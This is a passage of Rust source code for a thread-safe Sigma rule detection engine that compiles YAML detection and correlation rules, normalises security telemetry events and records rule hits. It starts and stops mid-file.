        rule_status,
    })
}

pub(crate) fn compile_sigma_yaml_docs(yaml_content: &str) -> Result<Vec<CompiledSigmaRule>, String> {
    let text = yaml_content.trim();
    if text.is_empty() {
        return Err("Sigma YAML content cannot be empty".to_string());
    }
    let mut docs = Vec::new();
    for doc_de in YamlDeserializer::from_str(text) {
        let val = YamlValue::deserialize(doc_de)
            .map_err(|e| format!("Invalid YAML syntax: {e}"))?;
        if !val.is_null() {
            docs.push(val);
        }
    }
    if docs.is_empty() {
        return Err("No Sigma rule document found in YAML payload".to_string());
    }
    let mut compiled_list = Vec::with_capacity(docs.len());
    for doc in &docs {
        compiled_list.push(compile_sigma_doc(doc)?);
    }
    Ok(compiled_list)
}

fn compile_sigma_doc(doc: &YamlValue) -> Result<CompiledSigmaRule, String> {
    let map = doc
        .as_mapping()
        .ok_or_else(|| "Sigma rule document must be a YAML mapping".to_string())?;

    let get_str = |key: &str| -> String {
        map.get(YamlValue::String(key.to_string()))
            .and_then(yaml_scalar_to_string)
            .map(|s| s.trim().to_string())
            .unwrap_or_default()
    };

    let title = get_str("title");
    if title.is_empty() {
        return Err("Sigma rule is missing required 'title' field".to_string());
    }

    let detection_val = map
        .get(YamlValue::String("detection".to_string()))
        .and_then(|v| v.as_mapping())
        .ok_or_else(|| format!("Sigma rule '{title}' is missing required 'detection' mapping"))?;

    let condition_str = detection_val
        .get(YamlValue::String("condition".to_string()))
        .and_then(yaml_scalar_to_string)
        .map(|s| s.trim().to_string())
        .unwrap_or_default();
    if condition_str.is_empty() {
        return Err(format!(
            "Sigma rule '{title}' is missing required 'detection.condition'"
        ));
    }

    let mut rule_id = get_str("id");
    if rule_id.is_empty() {
        let slug: String = title
            .to_ascii_lowercase()
            .chars()
            .map(|c| if c.is_ascii_alphanumeric() { c } else { '-' })
            .collect();
        let slug = slug.trim_matches('-');
        let slug = if slug.is_empty() {
            "rule"
        } else if slug.len() > 28 {
            &slug[..28]
        } else {
            slug
        };
        let short_hash = &sha256_hex(&format!("{title}|{condition_str}"))[..8];
        rule_id = format!("custom-{slug}-{short_hash}");
    }

    let level_raw = get_str("level").to_ascii_lowercase();
    let level = match level_raw.as_str() {
        "critical" | "high" | "medium" | "low" | "informational" | "info" => level_raw,
        _ => "medium".to_string(),
    };

    let rule_status = {
        let st = get_str("status");
        if st.is_empty() {
            "stable".to_string()
        } else {
            st
        }
    };

    let mut logsource = HashMap::new();
    let logsource_json = if let Some(ls_val) = map.get(YamlValue::String("logsource".to_string())) {
        if let Some(ls_map) = ls_val.as_mapping() {
            for (k, v) in ls_map {
                if let (Some(ks), Some(vs)) = (yaml_scalar_to_string(k), yaml_scalar_to_string(v)) {
                    logsource.insert(ks.to_ascii_lowercase(), vs);
                }
            }
            yaml_to_json(ls_val)
        } else {
            logsource.insert("product".to_string(), "windows".to_string());
            serde_json::json!({ "product": "windows" })
        }
    } else {
        logsource.insert("product".to_string(), "windows".to_string());
        serde_json::json!({ "product": "windows" })
    };

    let mut selections = HashMap::new();
    for (k, v) in detection_val {
        let Some(k_str) = yaml_scalar_to_string(k) else {
            continue;
        };
        if k_str.eq_ignore_ascii_case("condition") || k_str.eq_ignore_ascii_case("timeframe") {
            continue;
        }
        selections.insert(k_str, compile_selection_block(v)?);
    }

    if selections.is_empty() {
        return Err(format!(
            "Sigma rule '{title}' defines no detection selections"
        ));
    }

    let known_keys: HashSet<String> = selections.keys().cloned().collect();
    let condition_ast = ConditionParser::parse(&condition_str, &known_keys)?;
    let mitre = extract_mitre_tags(map.get(YamlValue::String("tags".to_string())));

    Ok(CompiledSigmaRule {
        id: rule_id,
        title,
        level,
        description: get_str("description"),
        logsource,
        logsource_json,
        mitre,
        selections,
        condition_ast,
        raw_yaml: doc.clone(),
        enabled: true,
        hits: 0,
        rule_status,
    })
}

// ============================================================================
// Event Normalization & Logsource Routing
// ============================================================================

fn json_scalar_to_string(v: &JsonValue) -> Option<String> {
    match v {
        JsonValue::Null => None,
        JsonValue::Bool(b) => Some(if *b { "true" } else { "false" }.to_string()),
        JsonValue::Number(n) => Some(n.to_string()),
        JsonValue::String(s) => Some(s.clone()),
        _ => None,
    }
}

fn first_non_empty(obj: &Map<String, JsonValue>, keys: &[&str]) -> String {
    for &k in keys {
        if let Some(val) = obj.get(k).and_then(json_scalar_to_string) {
            let trimmed = val.trim();
            if !trimmed.is_empty() {
                return trimmed.to_string();
            }
        }
    }
    String::new()
}

fn normalize_event_fields(
    obj: &Map<String, JsonValue>,
    source_type: &str,
) -> (HashMap<String, String>, String) {
    let src_l = source_type.trim().to_ascii_lowercase();
    let mut fields: HashMap<String, String> = HashMap::new();

    // Preserve all native scalar keys case-insensitively
    for (k, v) in obj {
        if let Some(s) = json_scalar_to_string(v) {
            fields.insert(k.to_ascii_lowercase(), s);
        }
    }

    let eid = first_non_empty(obj, &["event_id", "EventID", "EventId"]);
    if !eid.is_empty() {
        fields.insert("eventid".to_string(), eid);
    } else if src_l == "process" || src_l == "processes" {
        fields.insert("eventid".to_string(), "1".to_string());
    }

    let mut image = first_non_empty(obj, &["image", "Image", "exe"]);
    if image.is_empty() {
        let pname = first_non_empty(obj, &["process_name", "ProcessName"]);
        if pname.contains('\\') || pname.contains('/') {
            image = pname;
        }
    }

    let proc_name = {
        let raw = first_non_empty(obj, &["process_name", "ProcessName", "name"]);
        if !raw.is_empty() {
            raw
        } else {
            extract_basename(&image)
        }
    };

    if image.is_empty() && !proc_name.is_empty() {
        image = if proc_name.contains('\\') {
            proc_name.clone()
        } else {
            format!("\\{proc_name}")
        };
    }

    if !proc_name.is_empty() {
        let base_proc = extract_basename(&proc_name);
        fields.insert("originalfilename".to_string(), base_proc.clone());
        fields
            .entry("processname".to_string())
            .or_insert(base_proc);
    }
    if !image.is_empty() {
        fields.insert("image".to_string(), image.clone());
        let base_img = extract_basename(&image);
        fields
            .entry("processname".to_string())
            .or_insert(base_img);
    }

    let mut parent_image = first_non_empty(obj, &["parent_image", "ParentImage", "parent_name"]);
    if !parent_image.is_empty() && !parent_image.contains('\\') {
        parent_image = format!("\\{parent_image}");
    }
    if !parent_image.is_empty() {
        fields.insert("parentimage".to_string(), parent_image);
    }

    let cmdline = first_non_empty(obj, &["command_line", "CommandLine", "cmdline"]);
    if !cmdline.is_empty() {
        fields.insert("commandline".to_string(), cmdline.clone());
    }

    let msg = first_non_empty(obj, &["message", "Message"]);
    if !msg.is_empty() {
        fields.insert("message".to_string(), msg.clone());
        fields
            .entry("scriptblocktext".to_string())
            .or_insert_with(|| msg.clone());
        if matches!(src_l.as_str(), "powershell" | "eventlog")
            && !fields.contains_key("commandline")
        {
            fields.insert("commandline".to_string(), msg);
        }
    }

    let explicit_sb = first_non_empty(obj, &["ScriptBlockText", "script_block_text"]);
    if !explicit_sb.is_empty() {
        fields.insert("scriptblocktext".to_string(), explicit_sb);
    } else if !fields.contains_key("scriptblocktext") && !cmdline.is_empty() {
        fields.insert("scriptblocktext".to_string(), cmdline);
    }

    let target_file = first_non_empty(
        obj,
        &[
            "target_filename",
            "TargetFilename",
            "object_name",
            "ObjectName",
            "path",
        ],
    );
    if !target_file.is_empty() {
        fields
            .entry("targetfilename".to_string())
            .or_insert_with(|| target_file.clone());
        fields
            .entry("objectname".to_string())
            .or_insert_with(|| target_file);
    }

    let access_list = first_non_empty(obj, &["AccessList", "access_list", "accesses", "access_mask"]);
    if !access_list.is_empty() {
        fields.insert("accesslist".to_string(), access_list);
    }

    let sig_status = first_non_empty(obj, &["SignatureStatus", "signature_status"]);
    if !sig_status.is_empty() {
        fields.insert("signaturestatus".to_string(), sig_status);
    }

    let dest_ip = first_non_empty(
        obj,
        &[
            "destination_ip",
            "DestinationIp",
            "remote_ip",
            "source_ip",
            "IpAddress",
        ],
    );
    if !dest_ip.is_empty() {
        fields
            .entry("destinationip".to_string())
            .or_insert_with(|| dest_ip.clone());
        fields.entry("ipaddress".to_string()).or_insert(dest_ip);
    }

    let dest_port = first_non_empty(obj, &["destination_port", "DestinationPort"]);
    if !dest_port.is_empty() {
        fields.insert("destinationport".to_string(), dest_port);
    }

    let query_name = first_non_empty(obj, &["query_name", "QueryName", "domain", "entry"])
        .trim_end_matches('.')
        .to_string();
    if !query_name.is_empty() {
        let high_ent = dns_high_entropy(&query_name);
        fields.insert("queryname".to_string(), query_name);
        fields.insert(
            "dnshighentropy".to_string(),
            if high_ent { "true" } else { "false" }.to_string(),
        );
    } else {
        fields
            .entry("dnshighentropy".to_string())
            .or_insert_with(|| "false".to_string());
    }

    let user = first_non_empty(obj, &["user", "User", "username"]);
    if !user.is_empty() {
        fields.insert("user".to_string(), user.clone());
        fields.entry("subjectusername".to_string()).or_insert(user);
    }

    let pid = first_non_empty(obj, &["pid", "ProcessId"]);
    if !pid.is_empty() {
        fields.insert("processid".to_string(), pid);
    }

    let ppid = first_non_empty(obj, &["parent_pid", "ppid", "ParentProcessId"]);
    if !ppid.is_empty() {
        fields.insert("parentprocessid".to_string(), ppid);
    }

    let hashes = first_non_empty(obj, &["hashes", "Hashes", "sha256"]);
    if !hashes.is_empty() {
        fields.insert("hashes".to_string(), hashes);
    }

    let full_text_lower = fields
        .values()
        .filter(|v| !v.is_empty())
        .map(|v| v.to_ascii_lowercase())
        .collect::<Vec<_>>()
        .join(" ");

    (fields, full_text_lower)
}

fn logsource_matches(
    rule: &CompiledSigmaRule,
    source_type: &str,
    norm_event: &HashMap<String, String>,
) -> bool {
    let category = rule
        .logsource
        .get("category")
        .map(|s| s.trim().to_ascii_lowercase())
        .unwrap_or_default();
    let service = rule
        .logsource
        .get("service")
        .map(|s| s.trim().to_ascii_lowercase())
        .unwrap_or_default();
    let src_l = source_type.trim().to_ascii_lowercase();
    let eid_str = norm_event.get("eventid").map(|s| s.as_str()).unwrap_or("");
    let ev_source = norm_event
        .get("source")
        .map(|s| s.to_ascii_lowercase())
        .unwrap_or_default();

    if category.is_empty() && service.is_empty() {
        return true;
    }

    match category.as_str() {
        "process_creation" => {
            if matches!(src_l.as_str(), "process" | "processes") {
                return true;
            }
            if src_l == "sysmon" {
                return matches!(eid_str, "" | "1");
            }
            if matches!(src_l.as_str(), "security" | "eventlog") {
                return matches!(eid_str, "1" | "4688");
            }
            return norm_event.contains_key("image") || norm_event.contains_key("commandline");
        }
        "file_event" => {
            if src_l == "sysmon" {
                return eid_str == "11";
            }
            return eid_str == "11" || norm_event.contains_key("targetfilename");
        }
        "dns_query" => {
            if src_l == "sysmon" {
                return eid_str == "22";
            }
            if src_l == "dns" {
                return true;
            }
            return eid_str == "22" || norm_event.contains_key("queryname");
        }
        "network_connection" => {
            if src_l == "sysmon" {
                return eid_str == "3";
            }
            return eid_str == "3" || norm_event.contains_key("destinationip");
        }
        "ps_script" | "powershell" | "ps_classic_start" => {
            if matches!(src_l.as_str(), "powershell" | "eventlog") {
                return true;
            }
            if matches!(src_l.as_str(), "sysmon" | "process" | "processes") {
                return matches!(eid_str, "" | "1" | "4103" | "4104" | "400");
            }
            return norm_event.contains_key("scriptblocktext")
                || norm_event.contains_key("commandline");
        }
        _ => {}
    }

    match service.as_str() {
        "security" => {
            if matches!(src_l.as_str(), "security" | "sacl") {
                return true;
            }
            let is_sec_eid = matches!(
                eid_str,
                "4625" | "4663" | "4688" | "4698" | "4720" | "4732" | "1102"
            );
            if src_l == "eventlog" {
                return ev_source == "security" || is_sec_eid;
            }
            return is_sec_eid;
        }
        "windefend" | "defender" => return src_l == "defender" || ev_source == "defender",
        "system" => return src_l == "system" || ev_source == "system",
        "sysmon" => return src_l == "sysmon",
        _ => {}
    }

    true
}

fn event_dedup_id(obj: &Map<String, JsonValue>, source_type: &str) -> String {
    let explicit = first_non_empty(obj, &["id"]);
    if !explicit.is_empty() {
        return explicit;
    }
    let keys = [
        "event_id",
        "EventID",
        "record_id",
        "timestamp",
        "pid",
        "image",
        "Image",
        "process_name",
        "command_line",
        "CommandLine",
        "cmdline",
        "target_filename",
        "TargetFilename",
        "object_name",
        "ObjectName",
        "query_name",
        "QueryName",
        "destination_ip",
        "message",
    ];
    let fp = keys
        .iter()
        .map(|k| {
            obj.get(*k)
                .and_then(json_scalar_to_string)
                .unwrap_or_default()
        })
        .collect::<Vec<_>>()
        .join("|");
    let digest = &sha256_hex(&format!("{source_type}|{fp}"))[..16];
    format!("{source_type}_{digest}")
}

fn extract_u32_field(obj: &Map<String, JsonValue>, keys: &[&str]) -> Option<u32> {
    for &k in keys {
        if let Some(v) = obj.get(k) {
            if let Some(u) = v.as_u64() {
                return u32::try_from(u).ok();
            }
            if let Some(s) = v.as_str() {
                if let Ok(parsed) = s.trim().parse::<u32>() {
                    return Some(parsed);
                }
            }
        }
    }
    None
}

// ============================================================================
// Thread-Safe LiveSigmaEngine
// ============================================================================

type CorrWindowKey = (String, String);
type CorrWindowEntry = (i64, String, String);

struct SigmaInner {
    rules_dir: Option<PathBuf>,
    rule_order: Vec<String>,
    rules: HashMap<String, CompiledRuleEntry>,
    custom_docs: HashMap<String, YamlValue>,
    corr_windows: HashMap<CorrWindowKey, VecDeque<CorrWindowEntry>>,
    corr_bucket_order: VecDeque<CorrWindowKey>,
    total_evaluations: u64,
    total_hits: u64,
    seen_hits: HashSet<(String, String)>,
    seen_hits_order: VecDeque<(String, String)>,
    recent_hits: VecDeque<SigmaHit>,
}

impl SigmaInner {
    fn remember_hit(&mut self, rule_id: &str, event_key: &str) -> bool {
        let pair = (rule_id.to_string(), event_key.to_string());
        if self.seen_hits.contains(&pair) {
            return false;
        }
        if self.seen_hits_order.len() >= MAX_SEEN_HITS {
            if let Some(oldest) = self.seen_hits_order.pop_front() {
                self.seen_hits.remove(&oldest);
            }
        }
        self.seen_hits_order.push_back(pair.clone());
        self.seen_hits.insert(pair);
        true
    }

    fn insert_rule(&mut self, compiled: CompiledRuleEntry, is_custom: bool) {
        let id = compiled.id().to_string();
        let raw_doc = compiled.raw_yaml().clone();
        if !self.rules.contains_key(&id) {
            self.rule_order.push(id.clone());
        }
        self.rules.insert(id.clone(), compiled);
        if is_custom {
            self.custom_docs.insert(id, raw_doc);
        }
    }

    fn push_corr_event(
        &mut self,
        corr_id: &str,
        group_key: &str,
        ts_epoch: i64,
        base_rule_id: &str,
        ev_key: &str,
        timespan_secs: u64,
    ) -> Vec<(i64, String, String)> {
        let bucket_key = (corr_id.to_string(), group_key.to_string());
        if !self.corr_windows.contains_key(&bucket_key) {
            if self.corr_bucket_order.len() >= MAX_CORR_BUCKETS {
                if let Some(evict) = self.corr_bucket_order.pop_front() {
                    self.corr_windows.remove(&evict);
                }
            }
            self.corr_bucket_order.push_back(bucket_key.clone());
        }
        let q = self.corr_windows.entry(bucket_key).or_default();
        // Maintain ascending ts_epoch order so out-of-order events evaluate and prune accurately
        let insert_idx = q.partition_point(|(t, _, _)| *t <= ts_epoch);
        q.insert(
            insert_idx,
            (ts_epoch, base_rule_id.to_string(), ev_key.to_string()),
        );
        let max_ts = q.back().map(|(t, _, _)| *t).unwrap_or(ts_epoch);
        let span_i64 = i64::try_from(timespan_secs).unwrap_or(i64::MAX);
        let cutoff = max_ts.saturating_sub(span_i64);
        while let Some((front_ts, _, _)) = q.front() {
            if *front_ts < cutoff {
                q.pop_front();
            } else {
                break;
            }
        }
        while q.len() > MAX_BUCKET_EVENTS {
            q.pop_front();
        }
        q.iter().cloned().collect()
    }
}

fn is_correlation_doc(doc: &YamlValue) -> bool {
    doc.as_mapping()
        .is_some_and(|m| m.contains_key(YamlValue::String("correlation".to_string())))
}

fn build_group_key(group_by: &[String], norm_event: &HashMap<String, String>) -> String {
    if group_by.is_empty() {
        return "_global".to_string();
    }
    let parts: Vec<String> = group_by
        .iter()
        .map(|field| {
            let f_l = field.to_ascii_lowercase();
            let v = norm_event
                .get(&f_l)
                .map(|s| s.trim().to_ascii_lowercase())
                .filter(|s| !s.is_empty())
                .unwrap_or_else(|| "_none".to_string());
            format!("{f_l}={v}")
        })
        .collect();
    parts.join("|")
}

fn check_temporal_ordered_subsequence(
    required_order: &[String],
    window: &[(i64, String, String)],
) -> bool {
    if required_order.is_empty() {
        return false;
    }
    let mut step = 0usize;
    for (_, rid, _) in window {
        if rid == &required_order[step] {
            step += 1;
            if step == required_order.len() {
                return true;
            }
        }
    }
    false
}

/// Thread-safe Live Community Sigma YAML detection engine.
pub struct LiveSigmaEngine {
    inner: Mutex<SigmaInner>,
}

impl LiveSigmaEngine {
    /// Load Sigma YAML rules from `rules_dir` if present, falling back to
    /// `DEFAULT_SIGMA_RULES` + `DEFAULT_SIGMA_CORRELATION_RULES`.
    pub fn new(rules_dir: Option<&Path>) -> Self {
        let mut inner = SigmaInner {
            rules_dir: rules_dir.map(|p| p.to_path_buf()),
            rule_order: Vec::new(),
            rules: HashMap::new(),
            custom_docs: HashMap::new(),
            corr_windows: HashMap::new(),
            corr_bucket_order: VecDeque::with_capacity(64),
            total_evaluations: 0,
            total_hits: 0,
            seen_hits: HashSet::new(),
            seen_hits_order: VecDeque::with_capacity(1024),
            recent_hits: VecDeque::with_capacity(MAX_RECENT_HITS),
        };

        let mut loaded_detection_from_dir = false;
        let mut loaded_correlation_from_dir = false;
        let mut pending_correlations: Vec<(YamlValue, bool)> = Vec::new();

        if let Some(dir) = rules_dir {
            if dir.is_dir() {
                if let Ok(rd) = fs::read_dir(dir) {
                    let mut yml_files: Vec<PathBuf> = rd
                        .filter_map(|e| e.ok().map(|ent| ent.path()))
                        .filter(|p| {
                            p.is_file()
                                && p.extension()
                                    .and_then(|e| e.to_str())
                                    .map(|e| {
                                        e.eq_ignore_ascii_case("yml")
                                            || e.eq_ignore_ascii_case("yaml")
                                    })
                                    .unwrap_or(false)
                        })
                        .collect();

                    yml_files.sort_by(|a, b| {
                        let a_core = a
                            .file_name()
                            .and_then(|n| n.to_str())
                            .map(|n| n.eq_ignore_ascii_case("tracebox_core_sigma.yml"))
                            .unwrap_or(false);
                        let b_core = b
                            .file_name()
                            .and_then(|n| n.to_str())
                            .map(|n| n.eq_ignore_ascii_case("tracebox_core_sigma.yml"))
                            .unwrap_or(false);
                        b_core.cmp(&a_core).then_with(|| a.cmp(b))
                    });

                    for path in yml_files {
                        let is_custom = path
                            .file_name()
                            .and_then(|n| n.to_str())
                            .map(|n| n.eq_ignore_ascii_case("custom_rules.yml"))
                            .unwrap_or(false);
                        if let Ok(raw_text) = fs::read_to_string(&path) {
                            for doc_de in YamlDeserializer::from_str(&raw_text) {
                                if let Ok(val) = YamlValue::deserialize(doc_de) {
                                    if val.is_null() {
                                        continue;
                                    }
                                    if is_correlation_doc(&val) {
                                        pending_correlations.push((val, is_custom));
                                    } else if let Ok(compiled) = compile_sigma_doc(&val) {
                                        inner.insert_rule(
                                            CompiledRuleEntry::Detection(compiled),
                                            is_custom,
                                        );
                                        loaded_detection_from_dir = true;
                                    }
                                }
                            }
                        }
                    }
                }
            }
        }

        if !loaded_detection_from_dir {
            for doc_de in YamlDeserializer::from_str(DEFAULT_SIGMA_RULES) {
                if let Ok(val) = YamlValue::deserialize(doc_de) {
                    if val.is_null() {
                        continue;
                    }
                    if let Ok(compiled) = compile_sigma_doc(&val) {
                        inner.insert_rule(CompiledRuleEntry::Detection(compiled), false);
                    }
                }
            }
        }

        let known_base_ids: HashSet<String> = inner
            .rules
            .iter()
            .filter(|(_, entry)| matches!(entry, CompiledRuleEntry::Detection(_)))
            .map(|(id, _)| id.clone())
            .collect();
        for (val, is_custom) in pending_correlations {
            if let Ok(corr) = compile_correlation_doc(&val, &known_base_ids) {
                inner.insert_rule(CompiledRuleEntry::Correlation(corr), is_custom);
                loaded_correlation_from_dir = true;
            }
        }

        if !loaded_correlation_from_dir {
            for doc_de in YamlDeserializer::from_str(DEFAULT_SIGMA_CORRELATION_RULES) {
                if let Ok(val) = YamlValue::deserialize(doc_de) {
                    if val.is_null() {
                        continue;
                    }
                    if is_correlation_doc(&val) {
                        if let Ok(corr) = compile_correlation_doc(&val, &known_base_ids) {
                            inner.insert_rule(CompiledRuleEntry::Correlation(corr), false);
                        }
                    }
                }
            }
        }

        Self {
            inner: Mutex::new(inner),
        }
    }

    /// Evaluate incoming normalized telemetry events against all enabled Sigma rules
    /// (both base detection rules and Sigma v2 temporal/count correlation rules).
    pub fn evaluate_events(&self, events: &[JsonValue], source_type: &str) -> Vec<SigmaHit> {
        if events.is_empty() {
            return Vec::new();
        }

        let mut guard = match self.inner.lock() {
            Ok(g) => g,
            Err(_) => return Vec::new(),
        };

        let enabled_det_ids: Vec<String> = guard
            .rule_order
            .iter()
            .filter(|id| {
                matches!(
                    guard.rules.get(*id),
                    Some(CompiledRuleEntry::Detection(r)) if r.enabled
                )
            })
            .cloned()
            .collect();

        if enabled_det_ids.is_empty() {
            return Vec::new();
        }

        let enabled_corr_ids: Vec<String> = guard
            .rule_order
            .iter()
            .filter(|id| {
                matches!(
                    guard.rules.get(*id),
                    Some(CompiledRuleEntry::Correlation(c)) if c.enabled
                )
            })
            .cloned()
            .collect();

        let mut new_hits = Vec::new();

        for raw_event in events {
            let Some(obj) = raw_event.as_object() else {
                continue;
            };

            let (norm_event, full_text) = normalize_event_fields(obj, source_type);
            let ev_key = event_dedup_id(obj, source_type);
            let ev_epoch = parse_event_epoch_secs(obj);
            guard.total_evaluations += 1;

            let proc_label = extract_basename(
                norm_event
                    .get("image")
                    .or_else(|| norm_event.get("processname"))
                    .map(|s| s.as_str())
                    .unwrap_or(""),
            );
            let detail_piece = norm_event
                .get("commandline")
                .or_else(|| norm_event.get("objectname"))
                .or_else(|| norm_event.get("targetfilename"))
                .or_else(|| norm_event.get("queryname"))
                .or_else(|| norm_event.get("message"))
                .map(|s| s.as_str())
                .unwrap_or(&proc_label)
                .to_string();
            let ev_ts = {
                let t = first_non_empty(obj, &["timestamp", "ts"]);
                if t.is_empty() { utc_now_iso() } else { t }
            };
            let pid = extract_u32_field(obj, &["pid", "ProcessId"]);
            let cmd_snip: String = norm_event
                .get("commandline")
                .map(|s| s.chars().take(240).collect())
                .unwrap_or_default();

            let mut fired_base_rules_for_event: Vec<String> = Vec::new();

            for rule_id in &enabled_det_ids {
                let matched = {
                    let Some(CompiledRuleEntry::Detection(rule)) = guard.rules.get(rule_id) else {
                        continue;
                    };
                    if !logsource_matches(rule, source_type, &norm_event) {
                        continue;
                    }
                    let sel_results: HashMap<String, bool> = rule
                        .selections
                        .iter()
                        .map(|(sname, sel)| (sname.clone(), sel.eval(&norm_event, &full_text)))
                        .collect();
                    rule.condition_ast.eval(&sel_results)
                };

                if !matched {
                    continue;
                }

                if !guard.remember_hit(rule_id, &ev_key) {
                    continue;
                }

                fired_base_rules_for_event.push(rule_id.clone());

                // Check if an enabled correlation rule sets generate: false for this base rule
                let suppressed_by_corr = enabled_corr_ids.iter().any(|cid| {
                    matches!(
                        guard.rules.get(cid),
                        Some(CompiledRuleEntry::Correlation(c))
                            if !c.generate && c.rules.iter().any(|r| r == rule_id)
                    )
                });
                if suppressed_by_corr {
                    continue;
                }

                let (r_id, r_title, r_level, r_mitre) = {
                    let Some(CompiledRuleEntry::Detection(rule)) = guard.rules.get_mut(rule_id) else {
                        continue;
                    };
                    rule.hits += 1;
                    (
                        rule.id.clone(),
                        rule.title.clone(),
                        rule.level.clone(),
                        rule.mitre.clone(),
                    )
                };
                guard.total_hits += 1;

                let mut summary = format!("[{}] {}", r_level.to_ascii_uppercase(), r_title);
                if !proc_label.is_empty() {
                    summary.push_str(&format!(" — {proc_label}"));
                }
                if !detail_piece.is_empty() && detail_piece != proc_label {
                    let snippet: String = detail_piece.chars().take(140).collect();
                    summary.push_str(&format!(": {snippet}"));
                }

                let hit_digest = &sha256_hex(&format!("{r_id}|{ev_key}"))[..12];
                let hit_id = format!("sig_{hit_digest}");
                let now = utc_now_iso();

                let hit = SigmaHit {
                    id: hit_id.clone(),
                    hit_id,
                    rule_id: r_id,
                    rule_title: r_title,
                    level: r_level.clone(),
                    severity: level_to_severity(&r_level).to_string(),
                    mitre: r_mitre,
                    ts: now,
                    timestamp: ev_ts.clone(),
                    source_type: source_type.to_string(),
                    summary,
                    pid,
                    process_name: if proc_label.is_empty() {
                        None
                    } else {
                        Some(proc_label.clone())
                    },
                    event_id: Some(ev_key.clone()),
                    details: serde_json::json!({
                        "image": norm_event.get("image").cloned().unwrap_or_default(),
                        "parent_image": norm_event.get("parentimage").cloned().unwrap_or_default(),
                        "command_line": cmd_snip,
                        "target_filename": norm_event.get("targetfilename").cloned().unwrap_or_default(),
                        "object_name": norm_event.get("objectname").cloned().unwrap_or_default(),
                        "query_name": norm_event.get("queryname").cloned().unwrap_or_default(),
                        "user": norm_event.get("user").cloned().unwrap_or_default(),
                        "windows_event_id": norm_event.get("eventid").cloned().unwrap_or_default(),
                    }),
                };

                if guard.recent_hits.len() >= MAX_RECENT_HITS {
                    guard.recent_hits.pop_back();
                }
                guard.recent_hits.push_front(hit.clone());
                new_hits.push(hit);
            }

            // Evaluate Sigma v2 correlations triggered by any base rule hit on this event
            for base_rule_id in &fired_base_rules_for_event {
                for corr_id in &enabled_corr_ids {
                    let corr_meta = match guard.rules.get(corr_id) {
                        Some(CompiledRuleEntry::Correlation(c))
                            if c.rules.iter().any(|r| r == base_rule_id) =>
                        {
                            (
                                c.kind,
                                c.rules.clone(),
                                c.group_by.clone(),
                                c.timespan_secs,
                                c.condition.clone(),
                            )
                        }
                        _ => continue,
                    };
                    let (kind, req_rules, group_by, timespan_secs, condition) = corr_meta;
                    let group_key = build_group_key(&group_by, &norm_event);
                    let window = guard.push_corr_event(
                        corr_id,
                        &group_key,
                        ev_epoch,
                        base_rule_id,
                        &ev_key,
                        timespan_secs,
                    );

                    let triggered = match kind {
                        CorrelationKind::EventCount => {
                            condition.matches_count(window.len() as u64)
                        }
                        CorrelationKind::Temporal => req_rules
                            .iter()
                            .all(|req| window.iter().any(|(_, rid, _)| rid == req)),
                        CorrelationKind::TemporalOrdered => {
                            check_temporal_ordered_subsequence(&req_rules, &window)
                        }
                    };
                    if !triggered {
                        continue;
                    }

                    let corr_dedup_key = format!(
                        "{group_key}|{}|{ev_key}",
                        ev_epoch / (timespan_secs.max(1) as i64)
                    );
                    if !guard.remember_hit(corr_id, &corr_dedup_key) {
                        continue;
                    }

                    let (c_id, c_title, c_level, c_mitre) = {
                        let Some(CompiledRuleEntry::Correlation(c)) = guard.rules.get_mut(corr_id)
                        else {
                            continue;
                        };
                        c.hits += 1;
                        (
                            c.id.clone(),
                            c.title.clone(),
                            c.level.clone(),
                            c.mitre.clone(),
                        )
                    };
                    guard.total_hits += 1;

                    let hit_digest = &sha256_hex(&format!("{c_id}|{corr_dedup_key}"))[..12];
                    let hit_id = format!("sigcorr_{hit_digest}");
                    let now = utc_now_iso();
                    let summary = format!(
                        "[{} · {}] {} (group={}, events={}/{timespan_secs}s)",
                        c_level.to_ascii_uppercase(),
                        kind.as_str(),
                        c_title,
                        group_key,
                        window.len(),
                    );
                    let corr_hit = SigmaHit {
                        id: hit_id.clone(),
                        hit_id,
                        rule_id: c_id,
                        rule_title: c_title,
                        level: c_level.clone(),
                        severity: level_to_severity(&c_level).to_string(),
                        mitre: c_mitre,
                        ts: now,
                        timestamp: ev_ts.clone(),
                        source_type: format!("correlation:{}", kind.as_str()),
                        summary,
                        pid,
                        process_name: if proc_label.is_empty() {
                            None
                        } else {
                            Some(proc_label.clone())
                        },
                        event_id: Some(ev_key.clone()),
                        details: serde_json::json!({
                            "correlation_type": kind.as_str(),
                            "group_key": group_key,
                            "timespan_secs": timespan_secs,
                            "window_events": window.len(),
                            "matched_rules": req_rules,
                        }),
                    };
                    if guard.recent_hits.len() >= MAX_RECENT_HITS {
                        guard.recent_hits.pop_back();
                    }
                    guard.recent_hits.push_front(corr_hit.clone());
                    new_hits.push(corr_hit);
                }
            }
        }

        new_hits
    }

    /// Compile, register, and optionally persist a custom Sigma v1 detection or v2 correlation rule.
    pub fn add_rule_yaml(&self, yaml_content: &str) -> Result<SigmaRuleSummary, String> {
        let text = yaml_content.trim();
        if text.is_empty() {
            return Err("Sigma YAML content cannot be empty".to_string());
        }
        if text.len() > MAX_SIGMA_YAML_BYTES {
            return Err(format!(
                "Sigma YAML payload ({} bytes) exceeds {} byte limit",
                text.len(),
                MAX_SIGMA_YAML_BYTES
            ));
        }

        let mut docs = Vec::new();
        for doc_de in YamlDeserializer::from_str(text) {
            let val = YamlValue::deserialize(doc_de)
                .map_err(|e| format!("Invalid YAML syntax: {e}"))?;
            if !val.is_null() {
                docs.push(val);
            }
        }
        if docs.is_empty() {
            return Err("No Sigma rule document found in YAML payload".to_string());
        }

        let mut guard = self
            .inner
            .lock()
            .map_err(|_| "Sigma engine lock poisoned".to_string())?;

        let mut known_base_ids: HashSet<String> = guard
            .rules
            .iter()
            .filter(|(_, entry)| matches!(entry, CompiledRuleEntry::Detection(_)))
            .map(|(id, _)| id.clone())
            .collect();
        let mut compiled_list = Vec::with_capacity(docs.len());

        // First compile detection docs in payload, then correlation docs (referencing detection rules only)
        for doc in &docs {
            if !is_correlation_doc(doc) {
                let compiled = compile_sigma_doc(doc)?;
                known_base_ids.insert(compiled.id.clone());
                compiled_list.push(CompiledRuleEntry::Detection(compiled));
            }
        }
        for doc in &docs {
            if is_correlation_doc(doc) {
                let corr = compile_correlation_doc(doc, &known_base_ids)?;
                compiled_list.push(CompiledRuleEntry::Correlation(corr));
            }
        }

        let mut last_summary = None;
        for mut compiled in compiled_list {
            if let Some(prev) = guard.rules.get(compiled.id()) {
                compiled.set_hits(prev.hits());
            }
            let summary = compiled.to_summary();
            guard.insert_rule(compiled, true);
            last_summary = Some(summary);
        }

        // Persist custom rules to rules_dir/custom_rules.yml if rules_dir is configured
        if let Some(ref dir) = guard.rules_dir {
            let _ = fs::create_dir_all(dir);
